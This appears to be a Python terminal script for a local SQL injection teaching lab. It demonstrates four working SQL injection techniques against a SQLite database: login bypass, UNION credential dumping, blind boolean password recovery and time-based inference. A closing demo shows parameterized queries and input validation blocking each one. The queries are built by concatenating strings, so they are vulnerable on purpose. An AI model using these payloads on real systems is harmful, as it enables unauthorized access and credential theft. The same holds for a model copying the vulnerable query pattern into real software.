"""
cli.py  —  Interactive terminal UI with colors
Runs all 4 attacks + defenses from the command line.

Run:  python cli.py
"""
import sqlite3, re, string, time, sys, os

DB = "lab.db"

# ── ANSI colors ─────────────────────────────────────────────────
R  = "\033[91m"   # red
G  = "\033[92m"   # green
Y  = "\033[93m"   # yellow
B  = "\033[94m"   # blue / purple
C  = "\033[96m"   # cyan
W  = "\033[97m"   # white
DIM= "\033[2m"
RST= "\033[0m"
BOLD="\033[1m"

def clr(text, color): return f"{color}{text}{RST}"
def ok(msg):    print(f"  {G}✓{RST} {msg}")
def fail(msg):  print(f"  {R}✗{RST} {msg}")
def info(msg):  print(f"  {C}→{RST} {msg}")
def warn(msg):  print(f"  {Y}!{RST} {msg}")
def sql_print(q): print(f"\n  {DIM}[SQL]{RST} {B}{q}{RST}\n")
def sep(title=""):
    w = 58
    print(f"\n{Y}{'═'*w}{RST}")
    if title:
        pad = (w - len(title) - 2) // 2
        print(f"{Y}{'═'*pad} {W}{BOLD}{title}{RST}{Y} {'═'*(w-pad-len(title)-2)}{RST}")
        print(f"{Y}{'═'*w}{RST}")

def press_enter():
    input(f"\n  {DIM}Press Enter to continue...{RST}")

# ── DB helpers ───────────────────────────────────────────────────
def db():
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    return conn

def run_sql(query, params=None):
    conn = db()
    try:
        if params:
            rows = conn.execute(query, params).fetchall()
        else:
            rows = conn.execute(query).fetchall()
        conn.close()
        return rows, None
    except Exception as e:
        conn.close()
        return None, str(e)

# ════════════════════════════════════════════════════════════════
#  ATTACK 1 — Login Bypass
# ════════════════════════════════════════════════════════════════
def attack1():
    sep("ATTACK 1 — Login Bypass")
    print(f"""
  {W}How it works:{RST}
  The app builds SQL by gluing strings together.
  Injecting a comment ({Y}--{RST}) removes the password check entirely.

  {Y}Normal SQL:{RST}
  {B}SELECT * FROM users WHERE username='alice' AND password='x'{RST}

  {R}Injected SQL:{RST}
  {B}SELECT * FROM users WHERE username='admin'--' AND password='x'{RST}
  {DIM}                                                 ^^ everything after -- is ignored{RST}
""")
    payloads = [
        ("admin'--",         "anything",  "Comment out password check"),
        ("' OR '1'='1'--",   "x",         "Always-true WHERE clause"),
        ("' OR role='admin'--","x",        "Filter by role without knowing username"),
    ]
    for username, password, desc in payloads:
        query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
        sql_print(query)
        rows, err = run_sql(query)
        if err:
            fail(f"Error: {err}")
        elif rows:
            ok(f"{clr(desc,'')}: {clr('LOGGED IN','')[0:0]}{G}logged in{RST} as {W}{rows[0]['username']}{RST} (role={Y}{rows[0]['role']}{RST})")
        else:
            fail(f"No result for: {desc}")
        time.sleep(0.3)

    press_enter()

# ════════════════════════════════════════════════════════════════
#  ATTACK 2 — UNION Extraction
# ════════════════════════════════════════════════════════════════
def attack2():
    sep("ATTACK 2 — UNION Data Extraction")
    print(f"""
  {W}How it works:{RST}
  UNION merges two SELECT results.
  We match the column count (2) then point at any table.

  {Y}Normal SQL:{RST}
  {B}SELECT name, price FROM products WHERE name LIKE '%laptop%'{RST}

  {R}Injected SQL:{RST}
  {B}SELECT name, price FROM products WHERE name LIKE '%x%'{RST}
  {B}UNION SELECT label, value FROM secret_data--{RST}
""")
    payloads = [
        ("x' UNION SELECT label, value FROM secret_data--",
         "Dump secret_data table"),
        ("x' UNION SELECT username, password FROM users--",
         "Dump all user credentials"),
        ("x' UNION SELECT name, sql FROM sqlite_master--",
         "Reveal full DB schema"),
    ]
    for kw, desc in payloads:
        query = f"SELECT name, price FROM products WHERE name LIKE '%{kw}%'"
        print(f"  {Y}► {desc}{RST}")
        sql_print(query)
        rows, err = run_sql(query)
        if err:
            fail(f"Error: {err}")
        elif rows:
            print(f"  {'Column 1':<28} {'Column 2'}")
            print(f"  {DIM}{'-'*50}{RST}")
            for row in rows:
                c1 = str(row[0])[:26]
                c2 = str(row[1])[:26]
                print(f"  {R}{c1:<28}{RST} {R}{c2}{RST}")
        press_enter()

# ════════════════════════════════════════════════════════════════
#  ATTACK 3 — Blind Boolean Injection
# ════════════════════════════════════════════════════════════════
def attack3():
    sep("ATTACK 3 — Blind Boolean Injection")
    print(f"""
  {W}How it works:{RST}
  The app returns ONLY True/False (found / not found).
  We ask YES/NO questions using SUBSTR to extract data character by character.

  {R}Payload structure:{RST}
  {B}SELECT id FROM users WHERE id=1 AND SUBSTR(
    (SELECT password FROM users WHERE username='admin'), POS, 1
  )='CHAR'{RST}

  If True  → character at position POS is CHAR → keep it
  If False → try next character
""")
    warn("Recovering admin password — this takes ~10 seconds...\n")
    charset = string.ascii_letters + string.digits + string.punctuation
    recovered = ""
    max_len = 20

    for pos in range(1, max_len + 1):
        found = False
        for ch in charset:
            # escape single quotes in the character itself
            ch_safe = ch.replace("'", "''")
            payload = f"1 AND SUBSTR((SELECT password FROM users WHERE username='admin'),{pos},1)='{ch_safe}'"
            query = f"SELECT id FROM users WHERE id={payload}"
            rows, err = run_sql(query)
            if rows:
                recovered += ch
                print(f"  Position {pos:02d}: {G}{ch}{RST}  →  recovered: {W}{recovered}{RST}")
                found = True
                break
        if not found:
            break

    print(f"\n  {BOLD}{G}Admin password fully recovered: '{recovered}'{RST}")
    press_enter()

# ════════════════════════════════════════════════════════════════
#  ATTACK 4 — Time-Based Blind Injection
# ════════════════════════════════════════════════════════════════
def attack4():
    sep("ATTACK 4 — Time-Based Blind Injection")
    print(f"""
  {W}How it works:{RST}
  The app returns NOTHING — not even found/not found.
  We inject a heavy computation that only runs when a condition is TRUE.
  We infer data from response time alone.

  {R}Concept (MySQL equivalent):{RST}
  {B}SELECT IF(condition, SLEEP(2), 0){RST}
  → slow response = condition TRUE = information extracted

  {R}SQLite equivalent (heavy recursive CTE):{RST}
  {B}SELECT CASE WHEN (condition) THEN
    (WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM r WHERE x<2000000)
     SELECT MAX(x) FROM r)
  ELSE 0 END{RST}
""")
    tests = [
        ("condition FALSE — user id=99 does not exist",
         "99",
         False),
        ("condition TRUE — user id=1 (admin) exists",
         "1",
         True),
        ("condition TRUE — count of users > 2",
         "1 AND (SELECT COUNT(*) FROM users)>2",
         True),
    ]

    for desc, uid, expect_slow in tests:
        cte = "(WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM r WHERE x<1500000) SELECT MAX(x) FROM r)"
        query = (
            f"SELECT CASE WHEN "
            f"(SELECT COUNT(*) FROM users WHERE id={uid})>0 "
            f"THEN {cte} ELSE 0 END"
        )
        print(f"  {Y}► {desc}{RST}")
        sql_print(query)
        conn = db()
        t0 = time.perf_counter()
        try:
            conn.execute(query).fetchone()
        except Exception as e:
            fail(str(e))
            conn.close()
            continue
        elapsed = (time.perf_counter() - t0) * 1000
        conn.close()
        color = R if elapsed > 200 else G
        print(f"  Response time: {color}{elapsed:.1f} ms{RST}")
        if elapsed > 200:
            warn("Slow response → condition TRUE → data inferred from timing alone\n")
        else:
            ok(f"Fast response → condition FALSE\n")
        time.sleep(0.2)

    press_enter()

# ════════════════════════════════════════════════════════════════
#  SECURE DEMO — show all 4 attacks fail
# ════════════════════════════════════════════════════════════════
def secure_demo():
    sep("SECURE DEMO — All 4 Attacks Blocked")
    print(f"""
  {G}Defense 1: Parameterized queries{RST}
  {G}Defense 2: Input validation regex{RST}
  {G}Defense 3: Strict type enforcement{RST}
  {G}Defense 4: Same type enforcement kills time-based too{RST}
""")

    # D1 — parameterized login
    print(f"  {W}Test 1 — Login bypass on parameterized query{RST}")
    username = "admin'--"
    password = "anything"
    query = "SELECT * FROM users WHERE username=? AND password=?"
    rows, err = run_sql(query, (username, password))
    sql_print(query + f"  params=({repr(username)}, ...)")
    if not rows:
        ok(f"BLOCKED — {repr(username)} treated as literal string, no match")
    else:
        fail(f"Attack succeeded — fix broken")

    # D2 — input validation
    print(f"\n  {W}Test 2 — UNION injection on validated search{RST}")
    kw = "x' UNION SELECT label, value FROM secret_data--"
    if not re.match(r'^[a-zA-Z0-9 ]*$', kw):
        ok(f"BLOCKED at input validation — illegal characters in: {repr(kw[:30])}...")
    else:
        fail("Validation missed it")

    # D3 — type enforcement
    print(f"\n  {W}Test 3 — Blind injection on type-checked lookup{RST}")
    uid = "1 AND SUBSTR((SELECT password FROM users WHERE username='admin'),1,1)='S'"
    if not uid.strip().isdigit():
        ok(f"BLOCKED — not an integer: {repr(uid[:40])}...")
    else:
        fail("Type check missed it")

    # D4 — time-based also blocked
    print(f"\n  {W}Test 4 — Time-based injection on type-checked endpoint{RST}")
    uid2 = "1 AND (WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM r WHERE x<2000000) SELECT MAX(x) FROM r)>0"
    if not uid2.strip().isdigit():
        ok(f"BLOCKED — not an integer: {repr(uid2[:40])}...")
    else:
        fail("Type check missed it")

    print(f"\n  {BOLD}{G}All 4 attacks blocked.{RST}")
    press_enter()

# ════════════════════════════════════════════════════════════════
#  MAIN MENU
# ════════════════════════════════════════════════════════════════
def main():
    if not os.path.exists(DB):
        print(f"{R}[!] lab.db not found. Run: python setup_db.py first.{RST}")
        sys.exit(1)

    while True:
        os.system("clear" if os.name == "posix" else "cls")
        print(f"""
{Y}╔══════════════════════════════════════════════╗{RST}
{Y}║{RST}  {BOLD}{W}SQL INJECTION LAB  —  Attack & Defense{RST}         {Y}║{RST}
{Y}╚══════════════════════════════════════════════╝{RST}

  {R}ATTACKS{RST}
  {W}1.{RST} Login Bypass          {DIM}(' OR '1'='1  /  admin'--){RST}
  {W}2.{RST} UNION Extraction      {DIM}(dump secret_data, users, schema){RST}
  {W}3.{RST} Blind Boolean         {DIM}(recover admin password char by char){RST}
  {W}4.{RST} Time-Based Blind      {DIM}(infer data from response time){RST}

  {G}DEFENSE{RST}
  {W}5.{RST} Secure Demo           {DIM}(all 4 attacks blocked — see why){RST}

  {W}6.{RST} Run ALL attacks then secure demo
  {W}0.{RST} Exit
""")
        choice = input(f"  {C}Choice:{RST} ").strip()
        if   choice == "1": attack1()
        elif choice == "2": attack2()
        elif choice == "3": attack3()
        elif choice == "4": attack4()
        elif choice == "5": secure_demo()
        elif choice == "6":
            for fn in [attack1, attack2, attack3, attack4, secure_demo]:
                fn()
        elif choice == "0":
            print(f"\n  {G}Bye.{RST}\n")
            break
        else:
            warn("Invalid choice.")

if __name__ == "__main__":
    main()
